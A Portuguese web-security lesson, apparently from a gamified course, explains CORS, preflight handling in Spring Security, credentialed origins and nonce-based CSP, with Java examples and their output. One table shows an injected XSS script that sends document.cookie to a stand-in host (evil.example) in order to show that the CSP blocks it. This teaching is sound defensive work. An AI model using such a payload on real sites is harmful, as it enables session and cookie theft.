+++
title = "CORS e CSP"
npc = "Sentinela Bráulio"
hello = [
  "Das seteiras eu vejo quem chega e de que portão vem.",
  "Mensageiro de fora pode deixar a carta. Ler a resposta, só com o meu sinal.",
]
after = "Lista na mão, sinal só para quem consta, e nenhum script sem a marca do dia."

[techniques.explicit-origins]
name = "Lista fixa de origens"
desc = "Allow-Origin só para origens listadas, nunca o Origin refletido nem * com credenciais."

[techniques.cors-before-auth]
name = "CORS antes da autenticação"
desc = "http.cors() na cadeia do Spring Security responde o preflight, que chega sem token."

[techniques.csp-nonce]
name = "CSP com nonce"
desc = "script-src com nonce novo por resposta: só roda o script marcado, o injetado fica de fora."
+++

# Quem bloqueia é o navegador

- Origem é esquema + host + porta. O JavaScript pode enviar para outra origem, mas só lê a resposta se o servidor liberar.
- O CORS afrouxa a regra do navegador. Curl e Postman não têm CORS, e não protegem o servidor.
- Um 401 ou 500 sem os cabeçalhos de CORS aparece como "erro de CORS": veja o status real primeiro.
- CORS protege a leitura, não a escrita: um POST simples chega e executa.

## ideia.md

```md
# Quem bloqueia é o navegador
- **Origem** = esquema + host + porta. `api.loja.com.br` já é outra origem que `loja.com.br`.
- O JavaScript pode **enviar** para outra origem, mas não **ler** a resposta.
- O **CORS** (Cross-Origin Resource Sharing, Compartilhamento de Recursos entre Origens) é o servidor afrouxando isso com `Access-Control-Allow-Origin`.
- É a portaria: o entregador deixa o pacote, mas só sobe com aviso.
- Curl, Postman e chamada entre servidores não têm CORS.
- Um 401 ou 500 sem esse cabeçalho também vira "erro de CORS".
- CORS protege a leitura, não a escrita: um POST simples (formulário ou texto puro, sem preflight) chega e executa. Isso é papel da proteção contra **CSRF** (Cross-Site Request Forgery, Falsificação de Requisição entre Sites).
```

```notes
6 = "Sem navegador não há Origin, preflight nem bloqueio."
```

```panel
kind = "table"
title = "Página em https://loja.com.br chama…"
header = ["Destino", "Mesma origem?", "Por quê"]
rows = [
  ["`https://loja.com.br/api`", "sim", "esquema, host e porta iguais"],
  ["`https://api.loja.com.br`", "não", "host diferente"],
  ["`http://loja.com.br`", "não", "esquema diferente"],
  ["`https://loja.com.br:8443`", "não", "porta diferente"],
]
```

## Origem.java

```java
import java.net.URI;

public class Origem {
    static String origem(String url) {
        URI u = URI.create(url);
        int p = u.getPort() != -1 ? u.getPort()
            : u.getScheme().equals("https") ? 443 : 80;
        return u.getScheme() + "://" + u.getHost()
            + ":" + p;
    }

    public static void main(String[] args) {
        String pagina = "https://loja.com.br";
        for (String alvo : new String[] {
                "https://loja.com.br/api/pedidos",
                "https://api.loja.com.br/pedidos",
                "http://loja.com.br/pedidos",
                "https://loja.com.br:8443/pedidos"})
            System.out.println(alvo + "\n  mesma origem? "
                + origem(pagina).equals(origem(alvo)));
    }
}
```

```output
https://loja.com.br/api/pedidos
  mesma origem? true
https://api.loja.com.br/pedidos
  mesma origem? false
http://loja.com.br/pedidos
  mesma origem? false
https://loja.com.br:8443/pedidos
  mesma origem? false
```

```notes
6 = "Sem porta na URL, vale a padrão do esquema: 443 no https."
```

## incidente-frete.log

{{quiz:c1-incident-1}}

# O preflight e a cadeia do Spring

- Requisição simples sai direto. PUT, DELETE, application/json ou Authorization mandam antes um OPTIONS sem cookie nem token.
- No Spring quem responde o preflight é o processador de CORS, nunca o controller. Fora da lista: 403.
- Como o preflight não leva token, o CORS roda na cadeia do Security antes da autenticação: http.cors().

## ideia.md

```md
# O navegador pergunta antes
- **Simples** é o que um formulário já fazia: GET, HEAD ou POST de formulário ou texto. Sai direto.
- PUT, DELETE, `application/json` ou `Authorization`: antes vai um `OPTIONS`, o **preflight**.
- É o interfone: o porteiro confirma antes de a carta subir.
- Esse `OPTIONS` vai **sem cookie e sem token**.
- Quem responde é o filtro de CORS, não o controller.
- No Spring Security, `http.cors()` põe o CORS na cadeia antes da autenticação. Sem ele, o preflight sem token toma 401 antes de chegar a qualquer `@CrossOrigin`.
```

```panel
kind = "table"
title = "Preflight lado a lado"
header = ["Navegador pergunta", "Servidor responde (200)"]
rows = [
  ["`OPTIONS /api/pedidos`", "`Access-Control-Allow-Origin: https://loja.com.br`"],
  ["`Origin: https://loja.com.br`", "`Access-Control-Allow-Methods: GET,POST,PUT`"],
  ["`Access-Control-Request-Method: POST`", "`Access-Control-Allow-Headers: content-type`"],
  ["`Access-Control-Request-Headers: content-type`", "`Access-Control-Allow-Credentials: true`"],
  ["sem cookie, sem token", "`Access-Control-Max-Age: 3600` e `Vary: Origin`"],
]
```

## Preflight.java

```java
import org.springframework.web.cors.*;
import org.springframework.mock.web.*;

public class Preflight {
    static void tenta(CorsConfiguration cfg, String org,
            String cab) throws Exception {
        var req = new MockHttpServletRequest(
            "OPTIONS", "/api/pedidos");
        req.addHeader("Origin", org);
        req.addHeader("Access-Control-Request-Method",
            "POST");
        req.addHeader("Access-Control-Request-Headers",
            cab);
        var res = new MockHttpServletResponse();
        boolean pre = CorsUtils.isPreFlightRequest(req);
        new DefaultCorsProcessor()
            .processRequest(cfg, req, res);
        String ao = res.getHeader(
            "Access-Control-Allow-Origin");
        System.out.println(org + " " + cab);
        System.out.println("  preflight=" + pre
            + " status=" + res.getStatus()
            + " Allow-Origin=" + ao);
    }

    public static void main(String[] a)
            throws Exception {
        var cfg = new CorsConfiguration();
        cfg.addAllowedOrigin("https://loja.com.br");
        cfg.addAllowedMethod("GET");
        cfg.addAllowedMethod("POST");
        cfg.addAllowedMethod("PUT");
        cfg.addAllowedHeader("Content-Type");
        cfg.setAllowCredentials(true);
        tenta(cfg, "https://loja.com.br",
            "content-type");
        tenta(cfg, "https://loja.com.br",
            "authorization");
        tenta(cfg, "https://evil.example",
            "content-type");
    }
}
```

```output
https://loja.com.br content-type
  preflight=true status=200 Allow-Origin=https://loja.com.br
https://loja.com.br authorization
  preflight=true status=403 Allow-Origin=null
https://evil.example content-type
  preflight=true status=403 Allow-Origin=null
```

```notes
15 = "É preflight se for OPTIONS + Origin + Access-Control-Request-Method."
17 = "Os 403 são do processador: na vida real o navegador nem manda o pedido de verdade."
33 = "Só content-type está na lista. Cabeçalho pedido fora dela, ou origem fora de allowedOrigins, leva 403."
```

## incidente-header.log

{{quiz:c2-incident-1}}

# Credenciais pedem origem explícita

- Com cookie ou Authorization, o navegador exige a origem exata e Allow-Credentials: true. O * é recusado.
- O Spring lança IllegalArgumentException para * com credenciais. Para subdomínios, allowedOriginPatterns.
- Refletir o Origin com credenciais deixa qualquer site ler dados do logado. Responda só uma lista fixa.

## ideia.md

```md
# Com credencial, o crachá tem nome
- Com cookie ou `Authorization`, o `Access-Control-Allow-Origin` traz a origem **exata**, e vem `Allow-Credentials: true`.
- Liberar qualquer site com credencial deixaria qualquer um ler os dados de quem está logado.
- Subdomínios variáveis: `allowedOriginPatterns("https://*.loja.com.br")` devolve a origem exata recebida.
- Se a resposta varia com a origem, vai `Vary: Origin`. O Spring já põe.
- O cookie não depende do CORS: um formulário de outro site sai sem preflight e o leva junto, a menos que o cookie seja `SameSite=Lax` ou `Strict`.
```

```notes
5 = "Sem ele, um CDN (Content Delivery Network, Rede de Distribuição de Conteúdo) pode servir à evil.example a resposta feita para a loja."
```

## armadilha.java

{{quiz:c3-trap-1}}

## Credenciais.java

```java
import org.springframework.web.cors.CorsConfiguration;

public class Credenciais {
    public static void main(String[] args) {
        var errada = new CorsConfiguration();
        errada.addAllowedOrigin("*");
        errada.setAllowCredentials(true);
        try {
            errada.checkOrigin("https://loja.com.br");
        } catch (IllegalArgumentException e) {
            System.out.println("1) " + e.getMessage());
        }

        var certa = new CorsConfiguration();
        certa.addAllowedOriginPattern(
            "https://*.loja.com.br");
        certa.setAllowCredentials(true);
        System.out.println("2) " + certa.checkOrigin(
            "https://admin.loja.com.br"));
        System.out.println("3) " + certa.checkOrigin(
            "https://evil.example"));
    }
}
```

```output
1) When allowCredentials is true, allowedOrigins cannot contain the special value "*" since that cannot be set on the "Access-Control-Allow-Origin" response header. To allow credentials to a set of origins, list them explicitly or consider using "allowedOriginPatterns" instead.
2) https://admin.loja.com.br
3) null
```

```notes
20 = "null quer dizer: sem Allow-Origin, o navegador esconde a resposta."
```

# CSP: só roda script com a marca

- XSS é texto do usuário virando código. Escapar a saída é a defesa principal e a CSP é a segunda camada.
- Script inline injetado não roda sem unsafe-inline. O legítimo leva um nonce novo a cada resposta.
- default-src não cobre form-action nem frame-ancestors. Serviço que só devolve JSON fecha tudo: default-src 'none'.
- Em produção: Report-Only primeiro, corrigir, só então aplicar. O Spring Security não manda CSP.

## ideia.md

```md
# Só roda script com a marca
- **XSS** (Cross-Site Scripting, Script entre Sites) é texto do usuário virando código. Escapar a saída vem primeiro.
- A **CSP** (Content Security Policy, Política de Segurança de Conteúdo) é um cabeçalho: de onde a página carrega script, imagem e conexão.
- É a lista de convidados: script inline sem o nonce do dia não entra.
- O **nonce** é novo a cada resposta. Fixo, é senha publicada na página.
- `'unsafe-inline'` em `script-src`, sem nonce, libera todo script inline, inclusive o injetado.
- Para estrear, `Content-Security-Policy-Report-Only`: o navegador relata as violações sem bloquear nada.
- `form-action` e `frame-ancestors` não herdam do `default-src`.
- Serviço que só devolve **JSON** (JavaScript Object Notation, Notação de Objetos JavaScript): `default-src 'none'; frame-ancestors 'none'`.
```

```panel
kind = "table"
title = "Com a CSP desta página"
caption = "`Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-r4nd0m'; form-action 'self'; frame-ancestors 'none'`"
header = ["Script", "Resultado"]
rows = [
  ["`<script nonce=\"r4nd0m\">iniciarCheckout()</script>`", "roda"],
  ["`<script>fetch('https://evil.example?c='+document.cookie)</script>`", "bloqueado"],
]
```

## Nonce.java

```java
import java.security.SecureRandom;
import java.util.Base64;

public class Nonce {
    static final SecureRandom RND = new SecureRandom();

    static String nonce() {
        byte[] b = new byte[16];
        RND.nextBytes(b);
        return Base64.getEncoder().encodeToString(b);
    }

    static String csp(String nonce) {
        return "script-src 'self' 'nonce-" + nonce
            + "'; form-action 'self'; "
            + "frame-ancestors 'none'";
    }

    public static void main(String[] args) {
        String a = nonce(), b = nonce();
        System.out.println("tamanho: " + a.length());
        System.out.println("no cabeçalho? "
            + csp(a).contains("'nonce-" + a + "'"));
        System.out.println("iguais? " + a.equals(b));
    }
}
```

```output
tamanho: 24
no cabeçalho? true
iguais? false
```

```notes
9 = "SecureRandom, não Random: o nonce não pode ser previsível."
14 = "No Spring, policyDirectives escreve texto fixo e não troca {nonce}: o valor vem de um filtro ou HeaderWriter seu, exposto ao template."
```

## incidente-painel.log

{{quiz:c4-incident-1}}

# Mais fundo: o que o entrevistador cava

- Site não é origem: app e blog no mesmo domínio são origens diferentes e o mesmo site.
- SameSite=Lax não resolve sozinho. Atributo explícito e token CSRF.
- X-Total-Count pede Expose-Headers. O cache do preflight tem teto e chave por URL.
- Lista de hosts na CSP é contornável. A estrita usa nonce com strict-dynamic.

## incidente-total.log

{{quiz:c5-incident-1}}

## site-origem.md

```md
# Site, SameSite e CSP estrita
- **Site** = esquema + domínio registrável. `app.example.com` e `blog.example.com`: origens diferentes, o mesmo site.
- `SameSite=Lax` tira o cookie do POST de outro site, mas leva na navegação GET de topo. GET que muda estado ainda é explorável.
- Subdomínio comprometido é same-site e grava cookie para o pai. O prefixo `__Host-` prende o cookie ao host.
- Lista de hosts na CSP é contornável (JSONP, biblioteca antiga num CDN permitido). A estrita usa nonce ou hash.
- `'strict-dynamic'` passa a confiança a scripts criados por um script com nonce. Navegador novo ignora hosts e `'unsafe-inline'`.
- **DOM** XSS (Document Object Model, Modelo de Objeto do Documento): seu script confiável põe dado do atacante em `innerHTML`. Nonce não ajuda; Trusted Types sim.
```

```panel
kind = "table"
title = "SameSite"
header = ["Valor", "Vindo de outro site"]
rows = [
  ["`Strict`", "nunca leva o cookie"],
  ["`Lax`", "só na navegação de topo com GET"],
  ["`None`", "sempre leva (exige `Secure`)"],
]
```

## armadilha.java

{{quiz:c5-trap-1}}
